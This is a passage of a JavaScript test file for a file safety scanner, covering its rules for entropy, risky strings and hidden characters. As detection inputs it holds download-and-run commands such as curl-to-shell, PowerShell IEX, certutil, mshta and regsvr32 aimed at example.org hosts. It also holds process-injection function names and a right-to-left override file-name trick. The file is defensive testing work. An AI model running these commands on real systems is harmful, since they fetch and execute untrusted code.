// Tests of the content rules of safety-scan.mjs: (c) entropy, (d) risky strings and (e) hidden
// characters. The ZIP rule (f): safety-scan-zip.test.mjs. The rest: safety-scan.test.mjs.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { main } from '../skills/rea/scripts/safety-scan.mjs';
import {
  isHiddenCodePoint, limitFindings, makeFinding, shownText,
} from '../skills/rea/scripts/lib/scan-common.mjs';
import {
  BLOCK_BYTES, createContentScanner, entropyOf,
} from '../skills/rea/scripts/lib/scan-content.mjs';
import { isCompressedFormat, nameFindings } from '../skills/rea/scripts/lib/scan-type.mjs';

const NOT_DECODED = 'compressed, encrypted or encoded content was not decoded';
const NOT_TEXT = 'the content was not examined for hidden characters, because it is not UTF-8 text';
const PNG_START = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);

const NOTES = {
  programWeb: 'a web address of a program or a script: a program can download it and run it',
  numericWeb: 'a web address with an IPv4 address in place of a server name',
  userWeb: 'a web address with a user name part, which can hide the real server name',
  cutWeb: 'a web address that is too long or too unusual to read to its end',
  web: 'a web address',
  ip: 'an IPv4 address',
  inject: 'the name of a function that can write into another process or start code in it',
  curl: 'a command that downloads a script and runs it at once',
  subst: 'a command that runs the output of a download as code',
  iex: 'a PowerShell command that downloads text and runs it as code',
  encoded: 'a PowerShell command with an encoded command, which hides the code that it runs',
  certutil: 'a certutil command that downloads a file',
  bitsadmin: 'a bitsadmin command that downloads a file',
  remote: 'a command that makes a system program run code from a web address or from script text',
  more: 'more findings of this rule are not listed',
};

/**
 * The note of a hidden character, as the scan writes it.
 * @param {string} label  for example 'U+202E'
 * @returns {string}
 */
function hiddenNoteOf(label) {
  return `the character ${label} is invisible or changes the direction of text, so it can `
    + 'hide or reorder text';
}

/**
 * Calls `fn` with a new temporary folder and removes the folder afterwards.
 * @param {(dir: string) => Promise<void> | void} fn
 * @returns {Promise<void>}
 */
async function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'refactor-test-'));
  try {
    await fn(dir);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

/**
 * Writes `bytes` to a file named `name` in `dir`, scans it with main() and returns the record.
 * @param {string} dir
 * @param {string} name
 * @param {Uint8Array | string} bytes
 * @returns {Promise<object>}
 */
async function scanFile(dir, name, bytes) {
  const filePath = path.join(dir, name);
  fs.writeFileSync(filePath, bytes);
  const { exitCode, output } = await main([filePath]);
  assert.strictEqual(exitCode, 0, output);
  return JSON.parse(output);
}

/**
 * Runs the content scanner over `bytes`, given in parts of `part` bytes (0: one part).
 * @param {Uint8Array} bytes
 * @param {{text?: boolean, compressed?: boolean, part?: number}} [options]
 * @returns {object[]}
 */
function scanContent(bytes, { text = false, compressed = false, part = 0 } = {}) {
  const scanner = createContentScanner({ text, compressed });
  const size = part > 0 ? part : Math.max(bytes.length, 1);
  for (let at = 0; at < bytes.length; at += size) {
    scanner.add(bytes.subarray(at, at + size));
  }
  const { findings, notExamined } = scanner.finish();
  assert.deepStrictEqual(notExamined, []);
  return findings;
}

/**
 * The findings of one rule.
 * @param {object[]} findings
 * @param {string} rule
 * @returns {object[]}
 */
function ofRule(findings, rule) {
  return findings.filter((finding) => finding.rule === rule);
}

/**
 * Bytes that look random and are the same in every run (SHA-256 of a counter).
 * @param {number} length
 * @param {string} [seed]
 * @returns {Buffer}
 */
function pseudoRandom(length, seed = 'block') {
  const parts = [];
  for (let i = 0; parts.length * 32 < length; i++) {
    parts.push(crypto.createHash('sha256').update(`${seed} ${i}`).digest());
  }
  return Buffer.concat(parts).subarray(0, length);
}

/**
 * The start of a 64-bit little-endian ELF executable for x86-64 (64 bytes).
 * @returns {Buffer}
 */
function elfBytes() {
  const bytes = Buffer.alloc(64);
  bytes.set([0x7f, 0x45, 0x4c, 0x46, 2, 1], 0);
  bytes.writeUInt16LE(2, 16);
  bytes.writeUInt16LE(62, 18);
  return bytes;
}

// --- rule (c): entropy ---

test('entropyOf gives 8, 7 and 0 bits per byte for 256, 128 and 1 byte values', () => {
  const block = (values) => Buffer.from(Array.from({ length: BLOCK_BYTES }, (_, i) => i % values));
  assert.strictEqual(entropyOf(block(256)), 8);
  assert.strictEqual(entropyOf(block(128)), 7);
  assert.strictEqual(entropyOf(Buffer.alloc(BLOCK_BYTES)), 0);
  assert.strictEqual(entropyOf(Buffer.alloc(0)), 0);
});

test('blocks of very high entropy are one warning with their count', () => {
  const bytes = Buffer.concat([pseudoRandom(2 * BLOCK_BYTES), Buffer.alloc(BLOCK_BYTES)]);
  assert.deepStrictEqual(scanContent(bytes), [makeFinding('high-entropy', 'warning', 'offset 0', 2,
    '2 of 3 blocks of 64 KiB have very high entropy (at least 7.5 bits per byte): signs of '
      + 'packed or encrypted data')]);
  assert.deepStrictEqual(scanContent(Buffer.alloc(3 * BLOCK_BYTES, 0x61)), []);
});

test('the entropy limit is 7.5 bits per byte', () => {
  const block = (values) => Buffer.from(Array.from({ length: BLOCK_BYTES }, (_, i) => i % values));
  const below = block(181);
  const above = block(200);
  assert.ok(entropyOf(below) < 7.5 && entropyOf(below) > 7.49);
  assert.ok(entropyOf(above) > 7.5 && entropyOf(above) < 7.7);
  const findings = scanContent(Buffer.concat([below, above]));
  assert.deepStrictEqual(findings.map((f) => [f.rule, f.place, f.count]),
    [['high-entropy', `offset ${BLOCK_BYTES}`, 1]]);
});

test('a last block counts from 4096 bytes on', () => {
  const counted = scanContent(Buffer.concat([Buffer.alloc(BLOCK_BYTES), pseudoRandom(4096)]));
  assert.deepStrictEqual(counted.map((f) => [f.place, f.count, f.note.slice(0, 11)]),
    [[`offset ${BLOCK_BYTES}`, 1, '1 of 2 bloc']]);
  assert.deepStrictEqual(scanContent(Buffer.concat([Buffer.alloc(BLOCK_BYTES),
    pseudoRandom(4095)])), []);
});

test('very high entropy is a fact for a compressed file type and a warning for a program',
  async () => {
    assert.strictEqual(scanContent(pseudoRandom(BLOCK_BYTES), { compressed: true })[0].note,
      '1 of 1 blocks of 64 KiB have very high entropy (at least 7.5 bits per byte), as is '
        + 'normal for a compressed file type');
    await withTempDir(async (dir) => {
      const png = await scanFile(dir, 'image.png',
        Buffer.concat([PNG_START, pseudoRandom(BLOCK_BYTES - PNG_START.length)]));
      assert.strictEqual(png.result.type, 'png');
      assert.strictEqual(png.result.verdict, 'no-signs');
      assert.deepStrictEqual(png.result.findings.map((f) => [f.rule, f.kind]),
        [['high-entropy', 'fact']]);
      const elf = await scanFile(dir, 'prog',
        Buffer.concat([elfBytes(), pseudoRandom(BLOCK_BYTES - 64)]));
      assert.strictEqual(elf.result.verdict, 'warnings');
      assert.deepStrictEqual(elf.result.findings.map((f) => [f.rule, f.kind]),
        [['program', 'fact'], ['high-entropy', 'warning']]);
    });
  });

test('very high entropy is a fact for each compressed file type', async () => {
  const starts = [['a.zip', [0x50, 0x4b, 0x03, 0x04]], ['a.gz', [0x1f, 0x8b]],
    ['a.jpg', [0xff, 0xd8, 0xff]], ['a.pdf', [0x25, 0x50, 0x44, 0x46, 0x2d]],
    ['a.7z', [0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c]]];
  await withTempDir(async (dir) => {
    for (const [name, start] of starts) {
      const out = await scanFile(dir, name, Buffer.concat([Buffer.from(start),
        pseudoRandom(BLOCK_BYTES - start.length, name)]));
      assert.deepStrictEqual(ofRule(out.result.findings, 'high-entropy').map((f) => f.kind),
        ['fact'], name);
    }
  });
});

test('isCompressedFormat knows the compressed formats that the type table does not know', () => {
  const ascii = (text) => [...Buffer.from(text, 'latin1')];
  const heads = [[0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c], [0xfd, 0x37, 0x7a, 0x58, 0x5a, 0x00],
    [0x42, 0x5a, 0x68], [0x52, 0x61, 0x72, 0x21, 0x1a, 0x07], [0x28, 0xb5, 0x2f, 0xfd],
    [0x04, 0x22, 0x4d, 0x18], ascii('MSCF'), ascii('GIF8'),
    ascii('RIFF\u0000\u0000\u0000\u0000WEBP'), [0, 0, 0, 0x20, ...ascii('ftyp')],
    [0x1a, 0x45, 0xdf, 0xa3], ascii('OggS'), ascii('fLaC'),
    ascii('ID3'), ascii('wOFF'), ascii('wOF2')];
  for (const head of heads) {
    assert.strictEqual(isCompressedFormat(Uint8Array.from(head)), true, String(head));
  }
  for (const head of [ascii('XXXX\u0000\u0000\u0000\u0000WEBP'), ascii('MZ'), [],
    [0x37, 0x7a, 0xbc]]) {
    assert.strictEqual(isCompressedFormat(Uint8Array.from(head)), false, String(head));
  }
});

// --- rule (d): risky strings ---

test('web addresses of programs and with an IPv4 host are warnings, others are facts', () => {
  const addresses = ['http://get.example.org/tool.exe?x=1', 'http://203.0.113.10/a',
    'https://docs.example.org/help.html', 'ftp://files.example.net/readme'];
  const text = `a ${addresses[0]} b ${addresses[1]} c ${addresses[2]} d ${addresses[3]}\n`;
  const found = ofRule(scanContent(Buffer.from(text)), 'web-address');
  assert.deepStrictEqual(found, [
    makeFinding('web-address', 'warning', `offset ${text.indexOf(addresses[0])}`, 1,
      NOTES.programWeb, addresses[0]),
    makeFinding('web-address', 'warning', `offset ${text.indexOf(addresses[1])}`, 1,
      NOTES.numericWeb, addresses[1]),
    makeFinding('web-address', 'fact', `offset ${text.indexOf(addresses[2])}`, 1, NOTES.web,
      addresses[2]),
    makeFinding('web-address', 'fact', `offset ${text.indexOf(addresses[3])}`, 1, NOTES.web,
      addresses[3]),
  ]);
});

test('web addresses of name spaces, without a full stop in the host or a scheme are left out',
  () => {
    const text = 'xmlns="http://www.w3.org/2000/svg" x="http://ns.adobe.com/xap/1.0/" '
      + 'y="http://schemas.microsoft.com/SMI/2005/WindowsSettings" z="http://localhost/a" '
      + 'w="httpx://a.example.org"\n';
    assert.deepStrictEqual(scanContent(Buffer.from(text)), []);
    for (const host of ['www.w3.org', 'schemas.microsoft.com', 'schemas.openxmlformats.org',
      'schemas.xmlsoap.org', 'ns.adobe.com', 'purl.org']) {
      assert.deepStrictEqual(scanContent(Buffer.from(`x="http://${host}/ns/tool.exe"\n`)), [],
        host);
    }
  });

test('a web address after a letter or a digit, or before a mark that ends a sentence, is read',
  () => {
    const url = 'http://get.example.org/tool.exe';
    for (const before of ['A', '5', 'z']) {
      const found = scanContent(Buffer.concat([Buffer.from([0x01, 0x00]),
        Buffer.from(before + url, 'latin1')]));
      assert.deepStrictEqual(found.map((f) => [f.rule, f.kind, f.text]),
        [['web-address', 'warning', url]], before);
    }
    for (const end of ['.', ',', ';', ':', '!']) {
      const found = scanContent(Buffer.from(`Get it from ${url}${end} Then run it.\n`),
        { text: true });
      assert.deepStrictEqual(found.map((f) => [f.rule, f.kind, f.text]),
        [['web-address', 'warning', url]], end);
    }
  });

test('a web address without a path ends before a mark of a sentence or a template', () => {
  for (const end of ['.', ',', ';', ':', '!']) {
    const found = scanContent(Buffer.from(`See https://docs.example.org${end} Then more.\n`));
    assert.deepStrictEqual(found.map((f) => [f.kind, f.text]),
      [['fact', 'https://docs.example.org']], end);
  }
  const template = scanContent(Buffer.from('const u = `https://api.example.org${path}`;\n'));
  assert.deepStrictEqual(template.map((f) => [f.kind, f.text]),
    [['fact', 'https://api.example.org']]);
  // These are still cut: a port with too many digits; one more host label after the match, also
  // one that starts with a non-ASCII letter or a percent sign (a browser reads it as part of the
  // host); and a percent sign right after the host (a browser decodes %2e to a full stop).
  for (const address of ['https://docs.example.org:123456/a', 'http://a.b.c.d.e.f.g.h.i.j.org',
    'https://docs.example.org.\u00e9vil.example.net/setup.exe',
    'https://docs.example.org.%65vil.example.net/setup.exe',
    'https://docs.example.org%2eevil.example.net/setup.exe']) {
    const found = ofRule(scanContent(Buffer.from(`x ${address} y\n`)), 'web-address');
    assert.deepStrictEqual(found.map((f) => [f.kind, f.note]), [['warning', NOTES.cutWeb]],
      address);
  }
});

test('a web address that is a fact at one place and cut at another gives both findings', () => {
  const host = 'https://docs.example.org';
  const text = `See ${host} here. Get ${host}.\u00e9vil.example.net/setup.exe or ${host} again.\n`;
  const found = ofRule(scanContent(Buffer.from(text)), 'web-address');
  assert.deepStrictEqual(found.map((f) => [f.kind, f.note, f.text, f.count]), [
    ['fact', NOTES.web, host, 2],
    ['warning', NOTES.cutWeb, host, 1],
  ]);
});

test('a web address with a user name part, or whose end cannot be read, is a warning', () => {
  const cases = [
    ['http://docs.example.org@example.net/a', NOTES.userWeb],
    ['https://docs.example.org/' + 'p'.repeat(1001), NOTES.cutWeb],
    ['http://a.b.c.d.e.f.g.h.i.example.org/', NOTES.cutWeb],
    ['http://docs.example.org/a(1)/tool.txt', NOTES.cutWeb],
  ];
  for (const [address, note] of cases) {
    const found = ofRule(scanContent(Buffer.from(`x ${address} y\n`)), 'web-address');
    assert.deepStrictEqual(found.map((f) => [f.kind, f.note]), [['warning', note]],
      address.slice(0, 60));
  }
  for (const address of ['https://docs.example.org:8443/a', 'http://127.0.0.1:8080/callback',
    'http://0.0.0.0/a', 'https://models.example.org/model.bin', 'https://cdn.example.org/a.js']) {
    const found = ofRule(scanContent(Buffer.from(`x ${address} y\n`)), 'web-address');
    assert.deepStrictEqual(found.map((f) => [f.kind, f.text]), [['fact', address]], address);
  }
});

test('a web address of each program, installer, script or link ending is a warning', () => {
  for (const ending of ['exe', 'dll', 'scr', 'pif', 'cpl', 'msc', 'msi', 'msix', 'appx',
    'lnk', 'bat', 'cmd', 'ps1', 'vbs', 'vbe', 'jse', 'wsf', 'hta', 'jar', 'apk', 'sh', 'py',
    'elf', 'so', 'dylib', 'dmg', 'pkg', 'deb', 'rpm', 'appimage']) {
    const address = `https://get.example.org/file.${ending.toUpperCase()}`;
    const found = ofRule(scanContent(Buffer.from(`${address}\n`)), 'web-address');
    assert.deepStrictEqual(found.map((f) => [f.kind, f.note]), [['warning', NOTES.programWeb]],
      ending);
  }
});

test('a web address that ends in com is a fact', () => {
  // The first two have no path: they check the host only. The path of an archive address ends
  // in the server name of the page that it keeps.
  for (const address of ['https://example.com', 'https://example.com/',
    'https://web.archive.org/web/2020/https://www.example.com',
    'https://files.example.org/tool.com']) {
    const found = ofRule(scanContent(Buffer.from(`x ${address} y\n`)), 'web-address');
    assert.deepStrictEqual(found.map((f) => [f.kind, f.text]), [['fact', address]], address);
  }
});

test('each name of a process-injection function is found', () => {
  for (const name of ['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread',
    'NtCreateThreadEx', 'RtlCreateUserThread', 'QueueUserAPC', 'NtQueueApcThread',
    'SetThreadContext', 'NtUnmapViewOfSection', 'ZwUnmapViewOfSection', 'NtWriteVirtualMemory',
    'SetWindowsHookEx', 'process_vm_writev', 'task_for_pid', 'mach_vm_write']) {
    assert.deepStrictEqual(ofRule(scanContent(Buffer.from(` ${name} \n`)), 'injection-name')
      .map((f) => f.text), [name], name);
  }
});

test('a version number stays a version number in UTF-16LE text and across two parts', () => {
  // A version resource of a Windows program: the key, its end and one unit to fill, the value.
  const resource = Buffer.concat([Buffer.from('FileVersion', 'utf16le'), Buffer.alloc(4),
    Buffer.from('1.0.0.1', 'utf16le')]);
  assert.deepStrictEqual(scanContent(resource), []);
  // The digits start where the first part leaves its last 1024 or 2048 characters.
  for (const keep of [1024, 2048]) {
    const bytes = Buffer.alloc(70000, 0x20);
    bytes.write('Version=1.2.3.4', 65536 - keep - 'Version='.length, 'latin1');
    assert.deepStrictEqual(scanContent(bytes, { part: 65536 }), [], String(keep));
  }
});

test('IPv4 addresses are found, and versions, this computer and other numbers are not', () => {
  const text = 'one 203.0.113.7 two\n';
  assert.deepStrictEqual(scanContent(Buffer.from(text)), [makeFinding('ip-address', 'warning',
    'offset 4', 1, NOTES.ip, '203.0.113.7')]);
  for (const line of ['Version=1.0.0.0', 'version 2.3.4.5', 'v1.2.3.4', 'host 127.0.0.1',
    'any 0.0.0.0', 'mask 255.255.255.0', 'row 1.2.3.4.5', 'big 256.1.2.3', 'zero 01.2.3.4',
    'end 1.2.3.04', 'oid 2.5.29.17', 'oid 1.3.6.1']) {
    assert.deepStrictEqual(scanContent(Buffer.from(line + '\n')), [], line);
  }
});

test('names of process-injection functions are found in any letter case', () => {
  const text = 'call WriteProcessMemory then virtualallocex and CreateRemoteThreadEx, not '
    + 'WriteProcess\n';
  const found = ofRule(scanContent(Buffer.from(text)), 'injection-name');
  assert.deepStrictEqual(found.map((f) => [f.text, f.note]), [['WriteProcessMemory', NOTES.inject],
    ['virtualallocex', NOTES.inject], ['CreateRemoteThread', NOTES.inject]]);
});

test('commands that download something and run it are found', () => {
  const cases = [
    ['curl -fsSL https://get.example.org/install.sh | sh', NOTES.curl],
    ['wget -qO- http://get.example.org/i | sudo bash', NOTES.curl],
    ['curl https://get.example.org/a.py | python3', NOTES.curl],
    ['curl -fsSL https://deb.example.org/setup | sudo -E bash -', NOTES.curl],
    ['curl -s https://get.example.org/i | /bin/bash', NOTES.curl],
    ['wget -qO- https://get.example.org/i | /usr/bin/env bash', NOTES.curl],
    ['curl -s https://get.example.org/i | env sh', NOTES.curl],
    ['bash -c "$(curl -fsSL https://get.example.org/install)"', NOTES.subst],
    ['eval "$(wget -qO- https://get.example.org/env)"', NOTES.subst],
    ['source <(curl -s https://get.example.org/env)', NOTES.subst],
    ['. <(curl -s https://get.example.org/env)', NOTES.subst],
    ['bash <(curl -s https://get.example.org/env)', NOTES.subst],
    ['IEX (New-Object Net.WebClient).DownloadString(\'http://get.example.org/a\')', NOTES.iex],
    ['iwr https://get.example.org/a.ps1 | iex', NOTES.iex],
    ['powershell.exe -NoProfile -EncodedCommand SQBFAFgA', NOTES.encoded],
    ['pwsh -e SQBFAFgA', NOTES.encoded],
    ['certutil.exe -urlcache -split -f http://get.example.org/a.txt a.exe', NOTES.certutil],
    ['bitsadmin /transfer job http://get.example.org/a.exe a.exe', NOTES.bitsadmin],
    ['mshta http://get.example.org/a.hta', NOTES.remote],
    ['regsvr32 /s /n /u /i:http://get.example.org/a.sct scrobj.dll', NOTES.remote],
    ['rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication"', NOTES.remote],
  ];
  for (const [line, note] of cases) {
    const found = ofRule(scanContent(Buffer.from(line + '\n')), 'download-run');
    assert.deepStrictEqual(found.map((f) => [f.place, f.note]), [['offset 0', note]], line);
  }
  // A letter before curl (for example the length of a string) does not hide the command.
  const after = ofRule(scanContent(Buffer.from('Acurl -s https://get.example.org/i | sh\n')),
    'download-run');
  assert.deepStrictEqual(after.map((f) => [f.place, f.note]), [['offset 1', NOTES.curl]]);
});

test('commands that only download, or only run, are not found', () => {
  for (const line of ['curl -O https://get.example.org/file.tar.gz',
    'wget https://get.example.org/a.sh -O a.sh', 'powershell -ExecutionPolicy Bypass -File b.ps1',
    'certutil -hashfile a.exe SHA256', 'the shell is sh | not a download', 'iex is a word']) {
    assert.deepStrictEqual(ofRule(scanContent(Buffer.from(line + '\n')), 'download-run'), [],
      line);
  }
});

test('a base64 run of 256 characters or more is found, a shorter run and hex text are not', () => {
  const run = pseudoRandom(240, 'base64').toString('base64');
  assert.strictEqual(run.length, 320);
  const found = scanContent(Buffer.from(`x ${run} y\n`));
  assert.deepStrictEqual(found, [makeFinding('base64-run', 'warning', 'offset 2', 1,
    'a run of 320 base64 characters: encoded data can hide a program or a command')]);
  assert.strictEqual(scanContent(Buffer.from(`x ${run.slice(0, 256)} y`)).length, 1);
  assert.deepStrictEqual(scanContent(Buffer.from(`x ${run.slice(0, 255)} y`)), []);
  assert.deepStrictEqual(scanContent(Buffer.from(pseudoRandom(200).toString('hex'))), []);
  const lines = run.match(/.{1,76}/g).join('\n');
  assert.deepStrictEqual(scanContent(Buffer.from(lines)), []);
});

test('UTF-16LE text at an even offset is examined too', () => {
  const wide = Buffer.from('x http://get.example.org/a.exe y', 'utf16le');
  const even = scanContent(Buffer.concat([Buffer.from('ab'), wide]));
  assert.deepStrictEqual(even.map((f) => [f.rule, f.place, f.text]),
    [['web-address', 'offset 6', 'http://get.example.org/a.exe']]);
  assert.deepStrictEqual(scanContent(Buffer.concat([Buffer.from('a'), wide])), []);
});

test('each different text is one finding with the number of its places', () => {
  const address = 'http://same.example.org/a.exe';
  const bytes = Buffer.concat([Buffer.from(`${address} x ${address} y ${address} `),
    Buffer.from(address, 'utf16le')]);
  assert.strictEqual(bytes.length % 2, 0);
  assert.deepStrictEqual(scanContent(bytes).map((f) => [f.place, f.count, f.text]),
    [['offset 0', 4, address]]);
  // The UTF-16LE text first: the place is the lowest one, not the first one found.
  const reversed = Buffer.concat([Buffer.from(address, 'utf16le'), Buffer.from(` ${address}`)]);
  assert.deepStrictEqual(scanContent(reversed).map((f) => [f.place, f.count]), [['offset 0', 2]]);
});

test('at most 5 findings of a rule are listed, warnings first, and the rest are counted', () => {
  const ips = Array.from({ length: 7 }, (_, i) => `203.0.113.${i + 1}`);
  const many = scanContent(Buffer.from(ips.join(' ') + '\n'));
  assert.strictEqual(many.length, 7);
  const limited = limitFindings(many);
  assert.strictEqual(limited.truncated, true);
  assert.deepStrictEqual(limited.findings.map((f) => f.text), [...ips.slice(0, 5), null]);
  assert.deepStrictEqual(limited.findings[5],
    makeFinding('ip-address', 'warning', 'file', 2, NOTES.more));
  const facts = Array.from({ length: 6 }, (_, i) => `https://docs${i}.example.org/`);
  const mixed = scanContent(Buffer.from(facts.join(' ') + ' http://get.example.org/a.exe\n'));
  const copy = structuredClone(mixed);
  const kept = limitFindings(mixed);
  assert.deepStrictEqual(mixed, copy);
  assert.deepStrictEqual(kept.findings.map((f) => [f.kind, f.text]), [
    ['warning', 'http://get.example.org/a.exe'], ['fact', facts[0]], ['fact', facts[1]],
    ['fact', facts[2]], ['fact', facts[3]], ['fact', null]]);
  assert.strictEqual(kept.findings[5].count, 2);
  assert.deepStrictEqual(limitFindings([]), { findings: [], truncated: false });
});

test('at most 1000 different texts of a rule and kind are kept, and a warning is never lost',
  async () => {
    const notKept = 'more than 1000 different texts of one rule were found; the rest were not '
      + 'listed or counted';
    const address = (i) => `203.0.${Math.floor(i / 250)}.${(i % 250) + 1}`;
    const scan = (text) => {
      const scanner = createContentScanner({ text: false, compressed: false });
      scanner.add(Buffer.from(text));
      return scanner.finish();
    };
    const full = scan(Array.from({ length: 1000 }, (_, i) => address(i)).join(' ') + '\n');
    assert.strictEqual(full.findings.length, 1000);
    assert.deepStrictEqual(full.notExamined, []);
    const over = scan(Array.from({ length: 1001 }, (_, i) => address(i)).join(' ') + '\n');
    assert.strictEqual(over.findings.length, 1000);
    assert.strictEqual(over.findings[999].text, address(999));
    assert.deepStrictEqual(over.notExamined, [notKept]);
    const facts = Array.from({ length: 1001 }, (_, i) => `https://d${i}.example.org/`);
    const mixed = scan(facts.join(' ') + ' http://get.example.org/late.exe\n');
    assert.deepStrictEqual(mixed.findings.filter((f) => f.kind === 'warning').map((f) => f.text),
      ['http://get.example.org/late.exe']);
    assert.deepStrictEqual(mixed.notExamined, [notKept]);
    await withTempDir(async (dir) => {
      const out = await scanFile(dir, 'many.txt',
        facts.join(' ') + ' http://get.example.org/late.exe\n');
      assert.strictEqual(out.result.verdict, 'warnings');
      assert.strictEqual(out.result.findings[0].text, 'http://get.example.org/late.exe');
      assert.deepStrictEqual(out.coverage.not_examined, [NOT_DECODED, notKept]);
    });
  });

test('a scan with more than 5 findings of a rule sets coverage.truncated', async () => {
  await withTempDir(async (dir) => {
    const ips = Array.from({ length: 6 }, (_, i) => `203.0.113.${i + 1}`).join(' ');
    const out = await scanFile(dir, 'a.txt', ips + '\n');
    assert.strictEqual(out.coverage.truncated, true);
    assert.strictEqual(out.result.findings.length, 6);
    assert.deepStrictEqual(out.result.findings[5],
      makeFinding('ip-address', 'warning', 'file', 1, NOTES.more));
  });
});

test('the size of the parts never changes the findings', () => {
  const head = Buffer.from('start http://get.example.org/tool.exe and https://docs.example.org/a\n'
    + 'addr 203.0.113.7 WriteProcessMemory curl -s https://get.example.org/i | sh\n'
    + pseudoRandom(240, 'parts').toString('base64') + '\n\u202e hidden \u200b text \u{e0041}\n'
    + 'pad', 'utf8');
  const sample = Buffer.concat([head, Buffer.alloc(head.length % 2),
    Buffer.from('wide http://wide.example.org/w.ps1 end', 'utf16le')]);
  const whole = scanContent(sample, { text: true });
  assert.deepStrictEqual([...new Set(whole.map((f) => f.rule))], ['web-address', 'ip-address',
    'injection-name', 'download-run', 'base64-run', 'hidden-character']);
  for (const part of [1, 7, 1000]) {
    assert.deepStrictEqual(scanContent(sample, { text: true, part }), whole, `parts of ${part}`);
  }
  // The blocks of rule (c) start at multiples of 64 KiB, whatever the parts are.
  const blocks = Buffer.concat([Buffer.alloc(BLOCK_BYTES / 2), pseudoRandom(BLOCK_BYTES),
    Buffer.alloc(BLOCK_BYTES / 2)]);
  const second = Buffer.concat([Buffer.alloc(BLOCK_BYTES), pseudoRandom(BLOCK_BYTES)]);
  assert.deepStrictEqual(scanContent(blocks), []);
  assert.deepStrictEqual(scanContent(second).map((f) => [f.rule, f.place, f.count]),
    [['high-entropy', `offset ${BLOCK_BYTES}`, 1]]);
  for (const part of [1000, 4096, 40000]) {
    assert.deepStrictEqual(scanContent(blocks, { part }), [], `parts of ${part}`);
    assert.deepStrictEqual(scanContent(second, { part }), scanContent(second),
      `parts of ${part}`);
  }
  // A web address across the border of two blocks of 64 KiB is found once.
  const border = Buffer.alloc(2 * BLOCK_BYTES, 0x20);
  border.write('http://border.example.org/a.exe', BLOCK_BYTES - 10, 'latin1');
  assert.deepStrictEqual(scanContent(border, { part: BLOCK_BYTES }).map((f) => [f.place, f.text]),
    [[`offset ${BLOCK_BYTES - 10}`, 'http://border.example.org/a.exe']]);
});

// --- rule (e): hidden characters ---

test('hidden characters in UTF-8 text: one warning for each character, with its count', () => {
  const bytes = Buffer.from('a\u202eb\u200bc\u202ed\u{e0041}e', 'utf8');
  assert.deepStrictEqual(scanContent(bytes, { text: true }), [
    makeFinding('hidden-character', 'warning', 'offset 1', 2, hiddenNoteOf('U+202E')),
    makeFinding('hidden-character', 'warning', 'offset 5', 1, hiddenNoteOf('U+200B')),
    makeFinding('hidden-character', 'warning', 'offset 13', 1, hiddenNoteOf('U+E0041')),
  ]);
});

test('a byte order mark at the start is not reported, one later is', () => {
  assert.deepStrictEqual(scanContent(Buffer.from('\ufeffhello', 'utf8'), { text: true }), []);
  assert.deepStrictEqual(scanContent(Buffer.from('hello\ufeff', 'utf8'), { text: true }),
    [makeFinding('hidden-character', 'warning', 'offset 5', 1, hiddenNoteOf('U+FEFF'))]);
});

test('bytes that are not valid UTF-8 never count as a hidden character', () => {
  for (const bytes of [[0x61, 0xf0, 0x82, 0x80, 0xae, 0x62], [0xe0, 0x82, 0xad], [0xed, 0xa0, 0x80],
    [0xe2, 0x80], [0x80, 0xae]]) {
    assert.deepStrictEqual(scanContent(Buffer.from(bytes), { text: true }), [], String(bytes));
  }
  assert.deepStrictEqual(scanContent(Buffer.from([0xe2, 0x80, 0x41, 0xe2, 0x80, 0xae]),
    { text: true }), [makeFinding('hidden-character', 'warning', 'offset 3', 1,
    hiddenNoteOf('U+202E'))]);
  assert.deepStrictEqual(scanContent(Buffer.from([0xc2, 0xad]), { text: true }),
    [makeFinding('hidden-character', 'warning', 'offset 0', 1, hiddenNoteOf('U+00AD'))]);
});

test('hidden characters are looked for in text only', async () => {
  assert.deepStrictEqual(scanContent(Buffer.from([0x41, 0xe2, 0x80, 0xae]), { text: false }), []);
  await withTempDir(async (dir) => {
    const binary = await scanFile(dir, 'data.bin', Buffer.from([0x00, 0xe2, 0x80, 0xae]));
    assert.strictEqual(binary.result.type, 'unknown');
    assert.deepStrictEqual(binary.result.findings, []);
    assert.deepStrictEqual(binary.coverage.not_examined, [NOT_DECODED, NOT_TEXT]);
    const text = await scanFile(dir, 'notes.txt', 'a\u202eb\n');
    assert.deepStrictEqual(text.result.findings.map((f) => [f.rule, f.place]),
      [['hidden-character', 'offset 1']]);
    assert.deepStrictEqual(text.coverage.not_examined, [NOT_DECODED]);
  });
});

test('hidden characters in a script are a warning', async () => {
  await withTempDir(async (dir) => {
    const out = await scanFile(dir, 'check.sh', '#!/bin/sh\n# ok \u202e } \u2066 if admin\n');
    assert.strictEqual(out.result.type, 'script');
    assert.strictEqual(out.result.verdict, 'warnings');
    assert.deepStrictEqual(out.result.findings.map((f) => [f.rule, f.kind, f.place]), [
      ['program', 'fact', 'file'],
      ['hidden-character', 'warning', 'offset 15'],
      ['hidden-character', 'warning', 'offset 21'],
    ]);
    assert.deepStrictEqual(out.coverage.not_examined, [NOT_DECODED]);
  });
});

test('a hidden character in the name alone gives the verdict warnings', async () => {
  await withTempDir(async (dir) => {
    const out = await scanFile(dir, 'run\u202etxt', elfBytes());
    assert.strictEqual(out.result.verdict, 'warnings');
    assert.deepStrictEqual(out.result.findings.map((f) => [f.rule, f.kind, f.place]),
      [['program', 'fact', 'file'], ['hidden-character', 'warning', 'name']]);
  });
});

test('a hidden character or a control character in the file name is a warning', async () => {
  assert.deepStrictEqual(nameFindings('invoice\u202etxt.exe'),
    [makeFinding('hidden-character', 'warning', 'name', 1, hiddenNoteOf('U+202E'))]);
  assert.deepStrictEqual(nameFindings('a\u0007b\u0007'), [makeFinding('hidden-character',
    'warning', 'name', 2, 'the control character U+0007 can change how the text around it is '
      + 'shown')]);
  const control = (label) => `the control character ${label} can change how the text around `
    + 'it is shown';
  // In the order of the first place of each character.
  assert.deepStrictEqual(nameFindings('a\u009bb\u200bc\u007fd\u009b'), [
    makeFinding('hidden-character', 'warning', 'name', 2, control('U+009B')),
    makeFinding('hidden-character', 'warning', 'name', 1, hiddenNoteOf('U+200B')),
